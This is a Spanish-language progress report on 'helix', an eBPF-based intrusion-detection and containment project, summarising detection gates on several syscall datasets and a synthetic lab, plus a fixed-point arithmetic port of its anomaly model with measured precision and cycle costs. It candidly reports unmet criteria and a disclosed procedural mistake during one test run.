- Sigue siendo un laboratorio sintético: tráfico generado y ataques con guion, un solo
  kernel y una sola pasada.
- Un incidente durante la pasada: se recompilaron en el disco del anfitrión el sensor y el
  enforcer que el contenedor tenía montados. Los procesos ya en marcha siguieron con su
  binario (0 avisos del sensor, el estado se actualizó hasta el final), pero no debió
  hacerse. Está en `AGENTS.md`.

## Resumen de la puerta 1

| | Resultado |
|---|---|
| 1a · ADFA-LD | **no cruzada**: detecta el 100 % de los ataques, pero los falsos positivos quedan en el 1,05–1,19 % frente al ≤ 1 % pedido |
| 1b · laboratorio eBPF | **cruzada** en el segundo intento (5/5 detectados, 0 falsos positivos), con una contención de 4 de 6 |
| Mejora 1 · LSM-BPF | **cumplida**: contención de 6 de 6, y el bloqueo no sale de los cgroups vigilados |
| 1a′ · PLAID (datos nuevos) | **no cruzada**: 0,35 % de falsos positivos (✓), pero solo el 21,5 % de las trazas de ataque llega a limitar (✗); AUC 0,926 |
| 1b′ · laboratorio ampliado | **cruzada**: 0 falsos positivos (limitar o más) en 60 min de tráfico no visto con cuatro servicios; 5/5 ataques; contención 6/6 |
| Mejora 4 · motor | **cumplida**: ×3,2 (de 0,93 a 3,0 M llamadas/s en un hilo) con resultados idénticos byte a byte |
| Mejora 2 · sensor CO-RE | **cumplida**: sin pérdidas hasta 3 M llamadas/s; cierra tres fallos de seguridad del sensor anterior (líneas falsificadas, vigilante ciego por un byte no UTF-8, rutas vacías) y uno de helix (pérdidas de bpftrace en silencio); laboratorio igual de bien |

**La puerta 1 no está cruzada**: las dos pruebas offline fallan, cada una por un lado.
Según la regla del whitepaper («cada fase solo empieza cuando se cruza su puerta»), la
fase 2 no debería empezar todavía. Lo que falta, por orden de impacto:

1. Una prueba offline con nombres de programa (LID-DS 2021, que hay que bajar a mano).
   Con un único modelo general, helix falla en ADFA-LD y en PLAID por lados opuestos, y
   ninguno de los dos conjuntos permite juzgarlo como trabaja en vivo.
2. Llevar helix a una máquina real (`docs/despliegue.md`): el laboratorio ampliado (1b′)
   ya pasa con cuatro servicios y una hora de tráfico, y ni el sensor (mejora 2) ni el
   motor (mejora 4) son el límite.
3. Cerrar los huecos del bloqueo: `inode_create`, `path_mkdir`, `path_rename` y
   `bprm_check_security` (`exec`).

## Mejora 5 · el sistema inmune del núcleo, en aritmética entera — **cumplida**

Criterios y línea base fijados antes del código, en [`fase1.md`](fase1.md) (commit
`f625c9b`). Brutos en [`evidence/mejora5/`](evidence/mejora5/).

**Qué se hizo**:
- `Model::probability_fixed` sigue los mismos pasos de Witten-Bell en enteros: p · 2¹²⁰ en
  `u128`, con una multiplicación y división exactas que no desbordan.
- `math::log2_q16` saca el logaritmo de los bits del número: el exponente, y cada bit de la
  fracción elevando al cuadrado.
- El `Scorer` suma la ventana en enteros.
- Todo eso, con la característica `fixed` de `helix-immune`, que activa el núcleo y el host
  no. `lab/fixed-eval.sh` y `lab/fixed-compare.py` repiten y comparan las evaluaciones.

| Criterio | Resultado |
|---|---|
| C1 · el host no cambia | ✓ Los JSON y los informes de las tres evaluaciones de desarrollo son idénticos byte a byte a la línea base, que a su vez es la de N3.5 |
| C2 · precisión ≤ 2⁻¹² bits | ✓ La peor diferencia con `f64` es 1,53·10⁻⁵ bits: el redondeo a 2⁻¹⁶ de la coma fija. Se midió en modelos de orden 1 a 6 y 480 000 contextos con semilla fija. El logaritmo entero, frente a `libm`, difiere como mucho 1,52·10⁻⁵. Las 39 pruebas del motor pasan con las dos aritméticas |
| C3 · las mismas decisiones | ✓ Los umbrales difieren como mucho 1,02·10⁻⁵ bits por llamada, el AUC de ADFA-LD y PLAID es idéntico, y **ninguna** cuenta de aciertos ni de falsas alarmas cambia, en ningún nivel ni corpus (`compare.txt`). El JSON de LID-DS no lleva AUC |
| C4 · sobrecoste ≤ 97 468 ciclos | ✓ **86 577, 89 012 y 86 409** ciclos por ida y vuelta (antes, 194 937 de media): baja un 55 %. La ida y vuelta con el sistema inmune pasa de unos 278 000 ciclos a unos 170 000 |
| C5 · N1 a N4 en 3 de 3 | ✓ Los tres arranques cumplen todo, con N3.4 y N4.4 juzgando ya con la aritmética entera |

**Lectura honesta.**

- C4 se cumple por poco más de la mitad. El sistema inmune sigue costando unos 22 000
  ciclos por llamada juzgada. Lo que queda ya no es coma flotante: son las búsquedas del
  motor por proceso, la memoria de firmas y la lógica de escalada. Es lo siguiente que
  medir, si hace falta.
- La máquina es emulada, como en todas las medidas del núcleo.
- La primera versión de la prueba del logaritmo se salía de `u128` cerca de 2¹²⁶. En
  modo de depuración paraba la prueba, y en el de producción daba la vuelta en silencio,
  así que medía otros números. Ahora divide antes de multiplicar. Medida otra vez, la peor
  diferencia sigue en 1,52·10⁻⁵.
- Mientras se medía no corría ningún otro QEMU. Los dos contenedores que había en marcha
  llevaban horas parados.
